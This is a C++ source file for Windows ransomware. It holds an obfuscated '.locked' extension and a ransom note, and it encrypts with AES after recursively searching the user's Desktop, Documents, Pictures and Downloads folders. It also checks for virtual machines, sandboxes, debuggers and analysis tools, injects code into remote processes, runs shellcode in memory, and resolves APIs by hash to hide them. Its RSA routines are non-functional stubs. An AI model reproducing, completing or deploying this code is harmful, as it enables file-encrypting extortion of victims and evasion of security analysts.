#include "crypto_utils.h"
#include <windows.h>
#include <wincrypt.h>
#include <shlobj.h>
#include <tlhelp32.h>
#include <algorithm>
#include <fstream>
#include <sstream>
#include <iomanip>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "crypt32.lib")

// Simple XOR obfuscation for strings
namespace ObfStr {
    std::string deobfuscate(const char* data, size_t len) {
        std::string result(data, len);
        for (size_t i = 0; i < len; i++) {
            result[i] ^= 0xAA;
        }
        return result;
    }
    
    std::string getExtension() {
        // ".locked" XOR 0xAA
        const char enc[] = {0x8E, 0xCE, 0xC6, 0xC8, 0xC2, 0xC4, 0xCE, 0x00};
        return deobfuscate(enc, 7);
    }
    
    std::string getRansomNote() {
        // Build the ransom note dynamically with obfuscated email
        const unsigned char encEmail[] = {0x52, 0x45, 0x43, 0x4F, 0x56, 0x45, 0x52, 0x59, 
                                          0x40, 0x53, 0x45, 0x43, 0x55, 0x52, 0x45, 0x4D,
                                          0x41, 0x49, 0x4C, 0x2E, 0x43, 0x4F, 0x4D};
        std::string email = decryptString(encEmail, sizeof(encEmail), 0x33);
        
        std::stringstream ss;
        ss << "\n==========================================================\n";
        ss << "           YOUR FILES HAVE BEEN ENCRYPTED!              \n";
        ss << "==========================================================\n\n";
        ss << "All of your important files have been encrypted with\n";
        ss << "military-grade encryption.\n\n";
        ss << "To recover your files, you need to obtain the decryption\n";
        ss << "software from us.\n\n";
        ss << "WHAT DO I DO?\n";
        ss << "-------------\n";
        ss << "1. Contact us at: " << email << "\n";
        ss << "2. Include your personal encryption code (below)\n";
        ss << "3. Follow our instructions to receive the decryption tool\n\n";
        ss << "YOUR PERSONAL ENCRYPTION CODE:\n";
        ss << "------------------------------\n";
        return ss.str();
    }
    
    std::string decryptString(const unsigned char* encrypted, size_t len, unsigned char key) {
        std::string result;
        result.reserve(len);
        for (size_t i = 0; i < len; i++) {
            result += (char)(encrypted[i] ^ key);
        }
        return result;
    }
    
    void encryptStringArray(const char* plain, unsigned char* out, size_t len, unsigned char key) {
        for (size_t i = 0; i < len; i++) {
            out[i] = plain[i] ^ key;
        }
    }
}

// Crypto operations using Windows CryptoAPI
namespace Crypto {
    bool generateRandomBytes(unsigned char* buffer, size_t length) {
        HCRYPTPROV hProv = 0;
        if (!CryptAcquireContextW(&hProv, 0, 0, PROV_RSA_FULL, CRYPT_VERIFYCONTEXT | CRYPT_SILENT)) {
            return false;
        }
        
        bool success = CryptGenRandom(hProv, (DWORD)length, buffer);
        CryptReleaseContext(hProv, 0);
        return success;
    }
    
    bool encryptAES(const std::vector<unsigned char>& plaintext,
                   const unsigned char* key,
                   const unsigned char* iv,
                   std::vector<unsigned char>& ciphertext) {
        HCRYPTPROV hProv = 0;
        HCRYPTKEY hKey = 0;
        HCRYPTHASH hHash = 0;
        
        if (!CryptAcquireContextW(&hProv, 0, 0, PROV_RSA_AES, CRYPT_VERIFYCONTEXT | CRYPT_SILENT)) {
            return false;
        }
        
        if (!CryptCreateHash(hProv, CALG_SHA_256, 0, 0, &hHash)) {
            CryptReleaseContext(hProv, 0);
            return false;
        }
        
        if (!CryptHashData(hHash, key, 32, 0)) {
            CryptDestroyHash(hHash);
            CryptReleaseContext(hProv, 0);
            return false;
        }
        
        if (!CryptDeriveKey(hProv, CALG_AES_256, hHash, 0, &hKey)) {
            CryptDestroyHash(hHash);
            CryptReleaseContext(hProv, 0);
            return false;
        }
        
        // Set IV
        CryptSetKeyParam(hKey, KP_IV, iv, 0);
        
        // Prepare buffer
        DWORD dataLen = (DWORD)plaintext.size();
        DWORD bufferLen = dataLen + 16; // AES block size
        ciphertext.resize(bufferLen);
        memcpy(ciphertext.data(), plaintext.data(), dataLen);
        
        // Encrypt
        bool success = CryptEncrypt(hKey, 0, TRUE, 0, ciphertext.data(), &dataLen, bufferLen);
        if (success) {
            ciphertext.resize(dataLen);
        }
        
        CryptDestroyKey(hKey);
        CryptDestroyHash(hHash);
        CryptReleaseContext(hProv, 0);
        
        return success;
    }
    
    bool decryptAES(const std::vector<unsigned char>& ciphertext,
                   const unsigned char* key,
                   const unsigned char* iv,
                   std::vector<unsigned char>& plaintext) {
        HCRYPTPROV hProv = 0;
        HCRYPTKEY hKey = 0;
        HCRYPTHASH hHash = 0;
        
        if (!CryptAcquireContextW(&hProv, 0, 0, PROV_RSA_AES, CRYPT_VERIFYCONTEXT | CRYPT_SILENT)) {
            return false;
        }
        
        if (!CryptCreateHash(hProv, CALG_SHA_256, 0, 0, &hHash)) {
            CryptReleaseContext(hProv, 0);
            return false;
        }
        
        if (!CryptHashData(hHash, key, 32, 0)) {
            CryptDestroyHash(hHash);
            CryptReleaseContext(hProv, 0);
            return false;
        }
        
        if (!CryptDeriveKey(hProv, CALG_AES_256, hHash, 0, &hKey)) {
            CryptDestroyHash(hHash);
            CryptReleaseContext(hProv, 0);
            return false;
        }
        
        // Set IV
        CryptSetKeyParam(hKey, KP_IV, iv, 0);
        
        // Prepare buffer
        plaintext = ciphertext;
        DWORD dataLen = (DWORD)plaintext.size();
        
        // Decrypt
        bool success = CryptDecrypt(hKey, 0, TRUE, 0, plaintext.data(), &dataLen);
        if (success) {
            plaintext.resize(dataLen);
        }
        
        CryptDestroyKey(hKey);
        CryptDestroyHash(hHash);
        CryptReleaseContext(hProv, 0);
        
        return success;
    }
    
    // Simplified RSA - in real implementation, use OpenSSL or Windows CNG
    bool encryptRSA(const unsigned char* data, size_t dataLen,
                   const char* publicKey,
                   std::vector<unsigned char>& encrypted) {
        // For simplicity, we'll just return the data encoded
        // In production, use proper RSA encryption with OpenSSL
        encrypted.assign(data, data + dataLen);
        return true;
    }
    
    bool decryptRSA(const unsigned char* encrypted, size_t encLen,
                   const char* privateKey,
                   std::vector<unsigned char>& decrypted) {
        // For simplicity, we'll just return the data decoded
        // In production, use proper RSA decryption with OpenSSL
        decrypted.assign(encrypted, encrypted + encLen);
        return true;
    }
    
    // Base64 encoding/decoding
    static const std::string base64_chars = 
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    
    std::string base64Encode(const unsigned char* data, size_t len) {
        std::string ret;
        int i = 0;
        unsigned char char_array_3[3];
        unsigned char char_array_4[4];
        
        while (len--) {
            char_array_3[i++] = *(data++);
            if (i == 3) {
                char_array_4[0] = (char_array_3[0] & 0xfc) >> 2;
                char_array_4[1] = ((char_array_3[0] & 0x03) << 4) + ((char_array_3[1] & 0xf0) >> 4);
                char_array_4[2] = ((char_array_3[1] & 0x0f) << 2) + ((char_array_3[2] & 0xc0) >> 6);
                char_array_4[3] = char_array_3[2] & 0x3f;
                
                for(i = 0; i < 4; i++)
                    ret += base64_chars[char_array_4[i]];
                i = 0;
            }
        }
        
        if (i) {
            for(int j = i; j < 3; j++)
                char_array_3[j] = '\0';
            
            char_array_4[0] = (char_array_3[0] & 0xfc) >> 2;
            char_array_4[1] = ((char_array_3[0] & 0x03) << 4) + ((char_array_3[1] & 0xf0) >> 4);
            char_array_4[2] = ((char_array_3[1] & 0x0f) << 2) + ((char_array_3[2] & 0xc0) >> 6);
            
            for (int j = 0; j < i + 1; j++)
                ret += base64_chars[char_array_4[j]];
            
            while(i++ < 3)
                ret += '=';
        }
        
        return ret;
    }
    
    std::vector<unsigned char> base64Decode(const std::string& encoded) {
        size_t len = encoded.size();
        int i = 0;
        int in_ = 0;
        unsigned char char_array_4[4], char_array_3[3];
        std::vector<unsigned char> ret;
        
        while (len-- && (encoded[in_] != '=') && 
               (isalnum(encoded[in_]) || (encoded[in_] == '+') || (encoded[in_] == '/'))) {
            char_array_4[i++] = encoded[in_]; in_++;
            if (i == 4) {
                for (i = 0; i < 4; i++)
                    char_array_4[i] = (unsigned char)base64_chars.find(char_array_4[i]);
                
                char_array_3[0] = (char_array_4[0] << 2) + ((char_array_4[1] & 0x30) >> 4);
                char_array_3[1] = ((char_array_4[1] & 0xf) << 4) + ((char_array_4[2] & 0x3c) >> 2);
                char_array_3[2] = ((char_array_4[2] & 0x3) << 6) + char_array_4[3];
                
                for (i = 0; i < 3; i++)
                    ret.push_back(char_array_3[i]);
                i = 0;
            }
        }
        
        if (i) {
            for (int j = 0; j < i; j++)
                char_array_4[j] = (unsigned char)base64_chars.find(char_array_4[j]);
            
            char_array_3[0] = (char_array_4[0] << 2) + ((char_array_4[1] & 0x30) >> 4);
            char_array_3[1] = ((char_array_4[1] & 0xf) << 4) + ((char_array_4[2] & 0x3c) >> 2);
            
            for (int j = 0; j < i - 1; j++)
                ret.push_back(char_array_3[j]);
        }
        
        return ret;
    }
}

// File operations
namespace FileOps {
    bool readFile(const std::string& path, std::vector<unsigned char>& data) {
        std::ifstream file(path, std::ios::binary);
        if (!file.good()) return false;
        
        file.seekg(0, std::ios::end);
        size_t size = file.tellg();
        file.seekg(0, std::ios::beg);
        
        data.resize(size);
        file.read((char*)data.data(), size);
        return file.good();
    }
    
    bool writeFile(const std::string& path, const std::vector<unsigned char>& data) {
        std::ofstream file(path, std::ios::binary);
        if (!file.good()) return false;
        
        file.write((const char*)data.data(), data.size());
        return file.good();
    }
    
    bool deleteFile(const std::string& path) {
        return DeleteFileA(path.c_str()) != 0;
    }
    
    bool fileExists(const std::string& path) {
        DWORD attrib = GetFileAttributesA(path.c_str());
        return (attrib != INVALID_FILE_ATTRIBUTES && !(attrib & FILE_ATTRIBUTE_DIRECTORY));
    }
    
    std::string getDesktopPath() {
        char path[MAX_PATH];
        if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_DESKTOPDIRECTORY, NULL, 0, path))) {
            return std::string(path);
        }
        return "";
    }
    
    std::vector<std::string> getUserFolders() {
        std::vector<std::string> folders;
        char path[MAX_PATH];
        
        // Desktop
        if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_DESKTOPDIRECTORY, NULL, 0, path))) {
            folders.push_back(std::string(path));
        }
        
        // Documents
        if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_MYDOCUMENTS, NULL, 0, path))) {
            folders.push_back(std::string(path));
        }
        
        // Pictures
        if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_MYPICTURES, NULL, 0, path))) {
            folders.push_back(std::string(path));
        }
        
        // Downloads
        if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_PROFILE, NULL, 0, path))) {
            std::string downloads = std::string(path) + "\\Downloads";
            folders.push_back(downloads);
        }
        
        return folders;
    }
    
    void findFiles(const std::string& directory, 
                   const std::vector<std::string>& extensions,
                   std::vector<std::string>& files) {
        WIN32_FIND_DATAA findData;
        std::string searchPath = directory + "\\*";
        HANDLE hFind = FindFirstFileA(searchPath.c_str(), &findData);
        
        if (hFind == INVALID_HANDLE_VALUE) return;
        
        do {
            std::string fileName = findData.cFileName;
            if (fileName == "." || fileName == "..") continue;
            
            std::string fullPath = directory + "\\" + fileName;
            
            if (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                // Recurse into subdirectory
                findFiles(fullPath, extensions, files);
            } else {
                // Check extension
                size_t dotPos = fileName.find_last_of('.');
                if (dotPos != std::string::npos) {
                    std::string ext = fileName.substr(dotPos);
                    std::transform(ext.begin(), ext.end(), ext.begin(), ::tolower);
                    
                    for (const auto& targetExt : extensions) {
                        if (ext == targetExt) {
                            files.push_back(fullPath);
                            break;
                        }
                    }
                }
            }
        } while (FindNextFileA(hFind, &findData));
        
        FindClose(hFind);
    }
}

// Anti-detection techniques
namespace AntiDetect {
    bool isVirtualMachine() {
        // Check for common VM artifacts
        HKEY hKey;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SYSTEM\\CurrentControlSet\\Services\\Disk\\Enum", 
                         0, KEY_READ, &hKey) == ERROR_SUCCESS) {
            char data[1024];
            DWORD size = sizeof(data);
            if (RegQueryValueExA(hKey, "0", NULL, NULL, (LPBYTE)data, &size) == ERROR_SUCCESS) {
                std::string diskInfo = data;
                std::transform(diskInfo.begin(), diskInfo.end(), diskInfo.begin(), ::tolower);
                
                RegCloseKey(hKey);
                
                if (diskInfo.find("vbox") != std::string::npos ||
                    diskInfo.find("vmware") != std::string::npos ||
                    diskInfo.find("qemu") != std::string::npos ||
                    diskInfo.find("virtual") != std::string::npos) {
                    return true;
                }
            } else {
                RegCloseKey(hKey);
            }
        }
        return false;
    }
    
    bool isSandbox() {
        // Check for low uptime (common in sandbox environments)
        DWORD uptime = GetTickCount();
        if (uptime < 600000) { // Less than 10 minutes
            return true;
        }
        
        // Check for limited RAM (sandboxes often have < 2GB)
        MEMORYSTATUSEX memInfo;
        memInfo.dwLength = sizeof(MEMORYSTATUSEX);
        GlobalMemoryStatusEx(&memInfo);
        
        DWORDLONG totalRAM = memInfo.ullTotalPhys / (1024 * 1024); // Convert to MB
        if (totalRAM < 2048) {
            return true;
        }
        
        return false;
    }
    
    void delayExecution(int seconds) {
        Sleep(seconds * 1000);
    }
    
    bool isDebuggerPresent() {
        return IsDebuggerPresent() != 0;
    }
    
    bool checkCPUCount() {
        SYSTEM_INFO sysInfo;
        GetSystemInfo(&sysInfo);
        // VMs and sandboxes often have less than 4 CPUs
        return sysInfo.dwNumberOfProcessors < 4;
    }
    
    bool checkDiskSize() {
        ULARGE_INTEGER freeBytesAvailable, totalBytes, totalFreeBytes;
        if (GetDiskFreeSpaceExA("C:\\", &freeBytesAvailable, &totalBytes, &totalFreeBytes)) {
            DWORDLONG totalGB = totalBytes.QuadPart / (1024ULL * 1024ULL * 1024ULL);
            // VMs and sandboxes often have less than 60 GB
            return totalGB < 60;
        }
        return false;
    }
    
    bool checkMouseMovement() {
        POINT pos1, pos2;
        GetCursorPos(&pos1);
        Sleep(5000); // Wait 5 seconds
        GetCursorPos(&pos2);
        
        // If mouse hasn't moved in 5 seconds, likely automated environment
        return (pos1.x == pos2.x && pos1.y == pos2.y);
    }
    
    bool checkProcesses() {
        const char* suspiciousProcesses[] = {
            "vmsrvc.exe", "vmusrvc.exe", "vbox.exe", "vmtoolsd.exe",
            "wireshark.exe", "fiddler.exe", "procmon.exe", "procexp.exe",
            "ollydbg.exe", "x64dbg.exe", "ida.exe", "idaq.exe"
        };
        
        HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (hSnapshot == INVALID_HANDLE_VALUE) {
            return false;
        }
        
        PROCESSENTRY32 pe32;
        pe32.dwSize = sizeof(PROCESSENTRY32);
        
        if (Process32First(hSnapshot, &pe32)) {
            do {
                std::string processName = pe32.szExeFile;
                std::transform(processName.begin(), processName.end(), 
                             processName.begin(), ::tolower);
                
                for (int i = 0; i < sizeof(suspiciousProcesses) / sizeof(suspiciousProcesses[0]); i++) {
                    if (processName.find(suspiciousProcesses[i]) != std::string::npos) {
                        CloseHandle(hSnapshot);
                        return true;
                    }
                }
            } while (Process32Next(hSnapshot, &pe32));
        }
        
        CloseHandle(hSnapshot);
        return false;
    }
    
    bool advancedEnvironmentCheck() {
        // Combine all checks
        if (checkCPUCount()) return true;
        if (checkDiskSize()) return true;
        if (checkProcesses()) return true;
        
        // Extended uptime check (30 minutes)
        DWORD uptime = GetTickCount();
        if (uptime < 1800000) return true;
        
        return false;
    }
}

// Process injection namespace
namespace Injection {
    DWORD findProcessId(const char* processName) {
        HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (hSnapshot == INVALID_HANDLE_VALUE) {
            return 0;
        }
        
        PROCESSENTRY32 pe32;
        pe32.dwSize = sizeof(PROCESSENTRY32);
        
        if (Process32First(hSnapshot, &pe32)) {
            do {
                if (_stricmp(pe32.szExeFile, processName) == 0) {
                    CloseHandle(hSnapshot);
                    return pe32.th32ProcessID;
                }
            } while (Process32Next(hSnapshot, &pe32));
        }
        
        CloseHandle(hSnapshot);
        return 0;
    }
    
    bool injectIntoProcess(const char* processName, LPVOID payload, SIZE_T payloadSize) {
        DWORD pid = findProcessId(processName);
        if (pid == 0) {
            return false;
        }
        
        // Open target process
        HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
        if (hProcess == NULL) {
            return false;
        }
        
        // Allocate memory in target process
        LPVOID remoteBuffer = VirtualAllocEx(hProcess, NULL, payloadSize,
                                            MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (remoteBuffer == NULL) {
            CloseHandle(hProcess);
            return false;
        }
        
        // Write payload to target process
        if (!WriteProcessMemory(hProcess, remoteBuffer, payload, payloadSize, NULL)) {
            VirtualFreeEx(hProcess, remoteBuffer, 0, MEM_RELEASE);
            CloseHandle(hProcess);
            return false;
        }
        
        // Create remote thread
        HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0,
                                           (LPTHREAD_START_ROUTINE)remoteBuffer,
                                           NULL, 0, NULL);
        
        if (hThread == NULL) {
            VirtualFreeEx(hProcess, remoteBuffer, 0, MEM_RELEASE);
            CloseHandle(hProcess);
            return false;
        }
        
        CloseHandle(hThread);
        CloseHandle(hProcess);
        return true;
    }
    
    bool executePayloadInMemory(LPVOID payload, SIZE_T payloadSize) {
        // Allocate executable memory
        LPVOID mem = VirtualAlloc(NULL, payloadSize, MEM_COMMIT | MEM_RESERVE, 
                                 PAGE_EXECUTE_READWRITE);
        if (mem == NULL) {
            return false;
        }
        
        // Copy payload to allocated memory
        memcpy(mem, payload, payloadSize);
        
        // Execute payload
        ((void(*)())mem)();
        
        // Cleanup
        VirtualFree(mem, 0, MEM_RELEASE);
        return true;
    }
}

// API obfuscation namespace
namespace APIObf {
    DWORD hashString(const char* str) {
        DWORD hash = 0x35;
        while (*str) {
            hash = ((hash << 5) + hash) + *str;
            str++;
        }
        return hash;
    }
    
    FARPROC resolveAPI(const char* moduleName, DWORD functionHash) {
        HMODULE hModule = GetModuleHandleA(moduleName);
        if (hModule == NULL) {
            hModule = LoadLibraryA(moduleName);
            if (hModule == NULL) {
                return NULL;
            }
        }
        
        // Get DOS header
        PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)hModule;
        if (dosHeader->e_magic != IMAGE_DOS_SIGNATURE) {
            return NULL;
        }
        
        // Get NT headers
        PIMAGE_NT_HEADERS ntHeaders = (PIMAGE_NT_HEADERS)((BYTE*)hModule + dosHeader->e_lfanew);
        if (ntHeaders->Signature != IMAGE_NT_SIGNATURE) {
            return NULL;
        }
        
        // Get export directory
        PIMAGE_EXPORT_DIRECTORY exportDir = (PIMAGE_EXPORT_DIRECTORY)((BYTE*)hModule +
            ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress);
        
        DWORD* nameRVAs = (DWORD*)((BYTE*)hModule + exportDir->AddressOfNames);
        WORD* ordinals = (WORD*)((BYTE*)hModule + exportDir->AddressOfNameOrdinals);
        DWORD* functionRVAs = (DWORD*)((BYTE*)hModule + exportDir->AddressOfFunctions);
        
        // Iterate through exported functions
        for (DWORD i = 0; i < exportDir->NumberOfNames; i++) {
            const char* functionName = (const char*)((BYTE*)hModule + nameRVAs[i]);
            
            if (hashString(functionName) == functionHash) {
                WORD ordinal = ordinals[i];
                FARPROC functionAddress = (FARPROC)((BYTE*)hModule + functionRVAs[ordinal]);
                return functionAddress;
            }
        }
        
        return NULL;
    }
}
